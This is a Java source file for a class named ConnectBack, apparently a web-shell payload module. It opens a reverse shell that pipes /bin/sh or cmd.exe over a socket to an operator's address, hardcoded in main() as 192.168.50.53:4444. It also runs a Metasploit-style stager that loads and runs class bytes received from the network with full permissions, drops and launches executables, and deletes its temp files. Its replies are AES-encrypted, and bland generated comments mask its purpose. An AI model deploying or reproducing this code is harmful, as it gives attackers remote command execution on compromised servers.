package com.feishu.client.payload.java;

import com.unboundid.util.StaticUtils;
import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.io.PrintStream;
import java.lang.reflect.Method;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URL;
import java.net.URLConnection;
import java.security.AllPermission;
import java.security.CodeSource;
import java.security.Permissions;
import java.security.ProtectionDomain;
import java.security.cert.Certificate;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;
import java.util.Properties;
import java.util.Random;
import java.util.Stack;
import java.util.StringTokenizer;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import com.feishu.client.core.AppConstants;

public class ConnectBack extends ClassLoader implements Runnable {
    public static String type;
    public static String ip;
    public static String port;
    private Object Request;
    private Object Response;
    private Object Session;
    InputStream dn;
    OutputStream rm;
    private static final String OS_NAME = System.getProperty("os.name").toLowerCase(Locale.ENGLISH);
    private static final String PATH_SEP = System.getProperty("path.separator");
    private static final boolean IS_AIX = "aix".equals(OS_NAME);
    private static final boolean IS_DOS = PATH_SEP.equals(AppConstants.SEMICOLON);
    private static final String JAVA_HOME = System.getProperty("java.home");

    public ConnectBack(InputStream dn, OutputStream rm) {
        this.dn = dn;
        this.rm = rm;
    }

    public ConnectBack() {
    }

    /**
     * 作为入口方法接收上下文并触发结果写出。
     *
     * @param obj obj 参数
     * @return 处理后的结果数据
     */
    public boolean equals(Object obj) {
        Map<String, String> result = new HashMap<>();
        try {
            try {
                fillContext(obj);
                if (type.equals("shell")) {
                    shellConnect();
                } else if (type.equals("meter")) {
                    meterConnect();
                }
                result.put("status", "success");
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    return true;
                } catch (Exception e) {
                    return true;
                }
            } catch (Exception e2) {
                result.put("status", "fail");
                result.put("msg", e2.getMessage());
                try {
                    Object so2 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write2 = so2.getClass().getMethod("write", byte[].class);
                    write2.invoke(so2, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                    so2.getClass().getMethod("flush", new Class[0]).invoke(so2, new Object[0]);
                    so2.getClass().getMethod("close", new Class[0]).invoke(so2, new Object[0]);
                    return true;
                } catch (Exception e3) {
                    return true;
                }
            }
        } catch (Throwable th) {
            try {
                Object so3 = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write3 = so3.getClass().getMethod("write", byte[].class);
                write3.invoke(so3, Encrypt(buildJson(result, true).getBytes("UTF-8")));
                so3.getClass().getMethod("flush", new Class[0]).invoke(so3, new Object[0]);
                so3.getClass().getMethod("close", new Class[0]).invoke(so3, new Object[0]);
            } catch (Exception e4) {
            }
            throw th;
        }
    }

    /**
     * 运行 run 相关数据或状态。
     *
     */
    @Override // java.lang.Runnable
    public void run() {
        BufferedReader hz = null;
        BufferedWriter cns = null;
        try {
            hz = new BufferedReader(new InputStreamReader(this.dn));
            cns = new BufferedWriter(new OutputStreamWriter(this.rm));
            char[] buffer = new char[8192];
            while (true) {
                int length = hz.read(buffer, 0, buffer.length);
                if (length <= 0) {
                    break;
                }
                cns.write(buffer, 0, length);
                cns.flush();
            }
        } catch (Exception e) {
        }
        if (hz != null) {
            try {
                hz.close();
            } catch (Exception e2) {
                return;
            }
        }
        if (cns != null) {
            try {
                cns.close();
            } catch (Exception closeException) {
            }
        }
    }

    /**
     * 处理 shellConnect 业务逻辑。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void shellConnect() throws Exception {
        String ShellPath;
        try {
            if (System.getProperty("os.name").toLowerCase().indexOf("windows") == -1) {
                ShellPath = new String("/bin/sh");
            } else {
                ShellPath = new String("cmd.exe");
            }
            Socket socket = new Socket(ip, Integer.parseInt(port));
            Process process = Runtime.getRuntime().exec(ShellPath);
            new Thread(new ConnectBack(process.getInputStream(), socket.getOutputStream())).start();
            new Thread(new ConnectBack(socket.getInputStream(), process.getOutputStream())).start();
        } catch (Exception e) {
            throw e;
        }
    }

    /**
     * 处理 main 业务逻辑。
     *
     * @param args args 参数
     */
    public static void main(String[] args) {
        try {
            ConnectBack c = new ConnectBack();
            ip = "192.168.50.53";
            port = "4444";
            c.meterConnect();
        } catch (Exception e) {
        }
    }

    /**
     * 处理 meterConnect 业务逻辑。
     *
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void meterConnect() throws Exception {
        Socket socket;
        InputStream in;
        OutputStream out;
        Properties props = new Properties();
        String clazzFile = ConnectBack.class.getName().replace('.', '/') + ".class";
        props.put("LHOST", ip);
        props.put("LPORT", port);
        String executableName = props.getProperty("Executable");
        if (executableName != null) {
            File dummyTempFile = File.createTempFile("~spawn", ".tmp");
            dummyTempFile.delete();
            File tempDir = new File(dummyTempFile.getAbsolutePath() + ".dir");
            tempDir.mkdir();
            File executableFile = new File(tempDir, executableName);
            writeEmbeddedFile(ConnectBack.class, executableName, executableFile);
            props.remove("Executable");
            props.put("DroppedExecutable", executableFile.getCanonicalPath());
        }
        int spawn = Integer.parseInt(props.getProperty("Spawn", "0"));
        String droppedExecutable = props.getProperty("DroppedExecutable");
        if (spawn > 0) {
            props.setProperty("Spawn", String.valueOf(spawn - 1));
            File dummyTempFile2 = File.createTempFile("~spawn", ".tmp");
            dummyTempFile2.delete();
            File tempDir2 = new File(dummyTempFile2.getAbsolutePath() + ".dir");
            File propFile = new File(tempDir2, "metasploit.dat");
            File classFile = new File(tempDir2, clazzFile);
            classFile.getParentFile().mkdirs();
            writeEmbeddedFile(ConnectBack.class, clazzFile, classFile);
            if (props.getProperty("URL", "").startsWith("https:")) {
                writeEmbeddedFile(ConnectBack.class, "metasploit/PayloadTrustManager.class", new File(classFile.getParentFile(), "PayloadTrustManager.class"));
            }
            if (props.getProperty("AESPassword", null) != null) {
                writeEmbeddedFile(ConnectBack.class, "metasploit/AESEncryption.class", new File(classFile.getParentFile(), "AESEncryption.class"));
            }
            FileOutputStream fos = new FileOutputStream(propFile);
            props.store(fos, "");
            fos.close();
            Process proc = Runtime.getRuntime().exec(new String[]{getJreExecutable("java"), "-classpath", tempDir2.getAbsolutePath(), ConnectBack.class.getName()});
            proc.getInputStream().close();
            proc.getErrorStream().close();
            Thread.sleep(2000L);
            File[] files = {classFile, classFile.getParentFile(), propFile, tempDir2};
            for (int i = 0; i < files.length; i++) {
                for (int j = 0; j < 10 && !files[i].delete(); j++) {
                    files[i].deleteOnExit();
                    Thread.sleep(100L);
                }
            }
            return;
        }
        if (droppedExecutable != null) {
            File droppedFile = new File(droppedExecutable);
            try {
                if (!IS_DOS) {
                    try {
                        File.class.getMethod("setExecutable", Boolean.TYPE).invoke(droppedFile, Boolean.TRUE);
                    } catch (NoSuchMethodException e) {
                        Runtime.getRuntime().exec(new String[]{"chmod", "+x", droppedExecutable}).waitFor();
                    }
                }
            } catch (Exception e2) {
            }
            Runtime.getRuntime().exec(new String[]{droppedExecutable});
            if (!IS_DOS) {
                droppedFile.delete();
                droppedFile.getParentFile().delete();
                return;
            }
            return;
        }
        int lPort = Integer.parseInt(props.getProperty("LPORT", "4444"));
        String lHost = props.getProperty("LHOST", null);
        String url = props.getProperty("URL", null);
        if (lPort <= 0) {
            in = System.in;
            out = System.out;
        } else if (url != null) {
            if (url.startsWith("raw:")) {
                in = new ByteArrayInputStream(url.substring(4).getBytes("ISO-8859-1"));
            } else if (url.startsWith("https:")) {
                URLConnection uc = new URL(url).openConnection();
                Class.forName("metasploit.PayloadTrustManager").getMethod("useFor", URLConnection.class).invoke(null, uc);
                in = uc.getInputStream();
            } else {
                in = new URL(url).openStream();
            }
            out = new ByteArrayOutputStream();
        } else {
            if (lHost != null) {
                socket = new Socket(lHost, lPort);
            } else {
                ServerSocket serverSocket = new ServerSocket(lPort);
                socket = serverSocket.accept();
                serverSocket.close();
            }
            in = socket.getInputStream();
            out = socket.getOutputStream();
        }
        String aesPassword = props.getProperty("AESPassword", null);
        if (aesPassword != null) {
            Object[] streams = (Object[]) Class.forName("metasploit.AESEncryption").getMethod("wrapStreams", InputStream.class, OutputStream.class, String.class).invoke(null, in, out, aesPassword);
            in = (InputStream) streams[0];
            out = (OutputStream) streams[1];
        }
        StringTokenizer stageParamTokenizer = new StringTokenizer("Payload -- " + props.getProperty("StageParameters", ""), " ");
        String[] stageParams = new String[stageParamTokenizer.countTokens()];
        for (int i2 = 0; i2 < stageParams.length; i2++) {
            stageParams[i2] = stageParamTokenizer.nextToken();
        }
        new ConnectBack().bootstrap(in, out, props.getProperty("EmbeddedStage", null), stageParams);
    }

    /**
     * 写入 writeEmbeddedFile 相关数据或状态。
     *
     * @param clazz clazz 参数
     * @param resourceName resourceName 参数
     * @param targetFile targetFile 参数
     * @throws IOException 调用过程中发生业务处理异常时抛出
     */
    private static void writeEmbeddedFile(Class clazz, String resourceName, File targetFile) throws IOException {
        InputStream in = clazz.getResourceAsStream("/" + resourceName);
        FileOutputStream fos = new FileOutputStream(targetFile);
        byte[] buf = new byte[4096];
        while (true) {
            int len = in.read(buf);
            if (len != -1) {
                fos.write(buf, 0, len);
            } else {
                fos.close();
                return;
            }
        }
    }

    /**
     * 处理 bootstrap 业务逻辑。
     *
     * @param rawIn rawIn 参数
     * @param out out 参数
     * @param embeddedStageName embeddedStageName 参数
     * @param stageParameters stageParameters 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private final void bootstrap(InputStream rawIn, OutputStream out, String embeddedStageName, String[] stageParameters) throws Exception {
        Class<?> cls;
        try {
            DataInputStream in = new DataInputStream(rawIn);
            Permissions permissions = new Permissions();
            permissions.add(new AllPermission());
            ProtectionDomain pd = new ProtectionDomain(new CodeSource(new URL("file:///"), new Certificate[0]), permissions);
            if (embeddedStageName == null) {
                int length = in.readInt();
                do {
                    byte[] classfile = new byte[length];
                    in.readFully(classfile);
                    Class<?> clsDefineClass = defineClass(null, classfile, 0, length, pd);
                    cls = clsDefineClass;
                    resolveClass(clsDefineClass);
                    length = in.readInt();
                } while (length > 0);
            } else {
                cls = Class.forName("javapayload.stage." + embeddedStageName);
            }
            Object stage = cls.newInstance();
            cls.getMethod(AppConstants.ACTION_START, DataInputStream.class, OutputStream.class, String[].class).invoke(stage, in, out, stageParameters);
        } catch (Throwable t) {
            t.printStackTrace(new PrintStream(out));
        }
    }

    /**
     * 获取 getJreExecutable 相关数据或状态。
     *
     * @param command command 参数
     * @return 处理后的结果数据
     */
    private static String getJreExecutable(String command) {
        File jExecutable = null;
        if (IS_AIX) {
            jExecutable = findInDir(JAVA_HOME + "/sh", command);
        }
        if (jExecutable == null) {
            jExecutable = findInDir(JAVA_HOME + "/bin", command);
        }
        if (jExecutable != null) {
            return jExecutable.getAbsolutePath();
        }
        return addExtension(command);
    }

    /**
     * 新增 addExtension 相关数据或状态。
     *
     * @param command command 参数
     * @return 处理后的结果数据
     */
    private static String addExtension(String command) {
        return command + (IS_DOS ? ".exe" : "");
    }

    /**
     * 处理 findInDir 业务逻辑。
     *
     * @param dirName dirName 参数
     * @param commandName commandName 参数
     * @return 处理后的结果数据
     */
    private static File findInDir(String dirName, String commandName) {
        File dir = normalize(dirName);
        File executable = null;
        if (dir.exists()) {
            executable = new File(dir, addExtension(commandName));
            if (!executable.exists()) {
                executable = null;
            }
        }
        return executable;
    }

    /**
     * 处理 normalize 业务逻辑。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     */
    private static File normalize(String path) {
        Stack s = new Stack();
        String[] dissect = dissect(path);
        s.push(dissect[0]);
        StringTokenizer tok = new StringTokenizer(dissect[1], File.separator);
        while (tok.hasMoreTokens()) {
            String thisToken = tok.nextToken();
            if (!AppConstants.PACKAGE_SEPARATOR.equals(thisToken)) {
                if ("..".equals(thisToken)) {
                    if (s.size() < 2) {
                        return new File(path);
                    }
                    s.pop();
                } else {
                    s.push(thisToken);
                }
            }
        }
        StringBuffer sb = new StringBuffer();
        for (int i = 0; i < s.size(); i++) {
            if (i > 1) {
                sb.append(File.separatorChar);
            }
            sb.append(s.elementAt(i));
        }
        return new File(sb.toString());
    }

    /**
     * 处理 dissect 业务逻辑。
     *
     * @param path path 参数
     * @return 处理后的结果数据
     */
    private static String[] dissect(String path) {
        String root;
        String path2;
        char sep = File.separatorChar;
        String path3 = path.replace('/', sep).replace('\\', sep);
        int colon = path3.indexOf(58);
        if (colon > 0 && IS_DOS) {
            int next = colon + 1;
            String root2 = path3.substring(0, next);
            char[] ca = path3.toCharArray();
            root = root2 + sep;
            int next2 = ca[next] == sep ? next + 1 : next;
            StringBuffer sbPath = new StringBuffer();
            for (int i = next2; i < ca.length; i++) {
                if (ca[i] != sep || ca[i - 1] != sep) {
                    sbPath.append(ca[i]);
                }
            }
            path2 = sbPath.toString();
        } else if (path3.length() > 1 && path3.charAt(1) == sep) {
            int nextsep = path3.indexOf(sep, path3.indexOf(sep, 2) + 1);
            root = nextsep > 2 ? path3.substring(0, nextsep + 1) : path3;
            path2 = path3.substring(root.length());
        } else {
            root = File.separator;
            path2 = path3.substring(1);
        }
        return new String[]{root, path2};
    }

    /**
     * 构建 buildJson 相关数据或状态。
     *
     * @param entity entity 参数
     * @param encode encode 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                if (version.compareTo("1.9") >= 0) {
                    getClass();
                    Class<?> cls = Class.forName("java.util.Base64");
                    Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
                    value = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, value.getBytes("UTF-8"));
                } else {
                    getClass();
                    Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
                    value = ((String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, value.getBytes("UTF-8"))).replace(StaticUtils.EOL_LF, "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    /**
     * 加密 Encrypt 相关数据或状态。
     *
     * @param bs bs 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, AppConstants.AES_ALGORITHM);
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        return base64encode(bos.toByteArray()).getBytes();
    }

    /**
     * 处理 base64encode 业务逻辑。
     *
     * @param data data 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private String base64encode(byte[] data) throws Exception {
        String result;
        System.getProperty("java.version");
        try {
            getClass();
            Class<?> cls = Class.forName("java.util.Base64");
            Object Encoder = cls.getMethod("getEncoder", null).invoke(cls, null);
            result = (String) Encoder.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder, data);
        } catch (Throwable th) {
            getClass();
            Object Encoder2 = Class.forName("sun.misc.BASE64Encoder").newInstance();
            String result2 = (String) Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, data);
            result = result2.replace(StaticUtils.EOL_LF, "").replace("\r", "");
        }
        return result;
    }

    /**
     * 填充 fillContext 相关数据或状态。
     *
     * @param obj obj 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map<String, Object> objMap = (Map) obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    /**
     * 获取 getMagic 相关数据或状态。
     *
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; i++) {
            buf[i] = (byte) random.nextInt(256);
        }
        return buf;
    }
}
